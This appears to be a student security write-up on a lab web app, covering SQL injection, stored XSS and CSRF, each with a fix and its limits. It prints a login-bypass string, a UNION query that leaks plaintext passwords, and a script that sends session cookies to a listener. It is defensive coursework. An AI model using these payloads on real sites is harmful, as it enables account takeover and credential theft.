# CampusSwap Security Writeup — Assignment 4

## V1: SQL Injection — Authentication Bypass + Data Exfiltration

**Vulnerable code (server.js, POST /login and GET /search):**
Both the login and search queries were built by concatenating raw user input directly into SQL strings.

**Login payload:** username = `quartermaster' --`, password = anything

**Search payload:** `' UNION SELECT id, username || ':' || password, 0 FROM users --`

**Why it worked:** In login, the single quote closed the string early and `--` commented out the password check, letting the query match on username alone — logging in as the hidden `quartermaster` account with no password. In search, the UNION clause appended rows from the `users` table, matching the 3-column shape of the original query (id, title, price), leaking every user's plaintext password disguised as item titles.

**Fix:** Replaced both string-concatenated queries with parameterized queries using `?` placeholders, binding `username`/`password` and the search term as pure data via `better-sqlite3`'s `.get()`/`.all()` parameter arguments.

**Limitation:** Parameterization stops injection, but does not address weak passwords stored in plaintext, nor does it rate-limit repeated login attempts — a determined attacker could still brute-force weak credentials directly.

---

## V2: Stored XSS in Comments + Insecure Session Cookie

**Vulnerable code (views.js, renderItem):**
Every other field in the view layer used an `esc()` helper to HTML-encode output, except the comment body, which was inserted raw.

**Payload:** `<script>fetch('http://localhost:8000/?c=' + document.cookie)</script>`, posted as a comment while logged in as one user (mallory), then triggered by a second, unrelated user (alice) simply viewing the same item page.

**Why it worked:** The stored script executed in every visitor's browser, not just the poster's. Combined with the session cookie missing the `HttpOnly` flag, the injected script could read `document.cookie` directly and exfiltrate it to an attacker-controlled listener — demonstrated by successfully capturing alice's live session cookie via a local netcat listener.

**Fix:** Wrapped the comment body in the existing `esc()` function before rendering (matching every other field on the page), and added `httpOnly: true` and `sameSite: 'strict'` to the session cookie.

**Limitation:** Escaping output prevents this specific stored-XSS path, but any future output point that forgets to call `esc()` reopens the same class of bug. `HttpOnly` stops JavaScript from reading the cookie, but does not prevent the underlying stored XSS from running other harmful actions in the victim's session (e.g., posting more malicious comments, or submitting forms on the victim's behalf).

---

## V3: CSRF on Wallet Transfer

**Vulnerable code (server.js, POST /wallet/transfer):**
The transfer endpoint was authenticated purely by the session cookie, with no anti-CSRF token and no `SameSite` restriction on the cookie.

**Attack concept:** A hidden auto-submitting form on an attacker-controlled page (`csrf-poc.html`), pointed at `/wallet/transfer`, would silently move a logged-in victim's credits the moment they opened the page — no click required — because the browser automatically attaches cookies to any request regardless of which site initiated it.

**Fix:** Added `sameSite: 'strict'` to the session cookie, which instructs the browser to withhold the cookie on any request originating from a different site, breaking the CSRF mechanism at the browser level.

**Note on testing:** When attempting to demonstrate the pre-fix vulnerability live, the attack did not succeed even without an explicit `SameSite` attribute set. This is because modern Chrome defaults cookies to `SameSite=Lax` when no attribute is specified, which already blocks cookies on cross-site POST requests. This is a browser-level mitigation, not a fix in the application itself — the application still lacked any anti-CSRF token and did not explicitly set `SameSite`, meaning it relied entirely on browser defaults rather than an intentional server-side control. Explicitly setting `sameSite: 'strict'` removes that reliance on default behavior, protects against older or misconfigured browsers/proxies, and makes the security intent explicit in the code rather than implicit in browser version behavior.

**Limitation:** `SameSite=Strict` blocks cross-site requests carrying the cookie, but a defense-in-depth approach would also add a dedicated anti-CSRF token per form, which protects against edge cases (e.g., some legitimate cross-site navigation flows) that `SameSite=Strict` can occasionally break, and does not depend on cookie attribute support at all.

---

## Verification

- V1: Both the login bypass and search UNION exfiltration were confirmed via `exploits/sqli.sh`, returning no successful bypass and no leaked data after the fix.
- V2: The stored XSS payload rendered as literal text after the fix, and a subsequent attempt to capture a victim's session cookie via netcat listener returned no connection.
- V3: The session cookie fix (`httpOnly` + `sameSite: 'strict'`) was manually verified in server.js; the CSRF proof-of-concept was attempted both before and after the fix, with browser-level `SameSite=Lax` defaults complicating a clean "before" demonstration (see note above).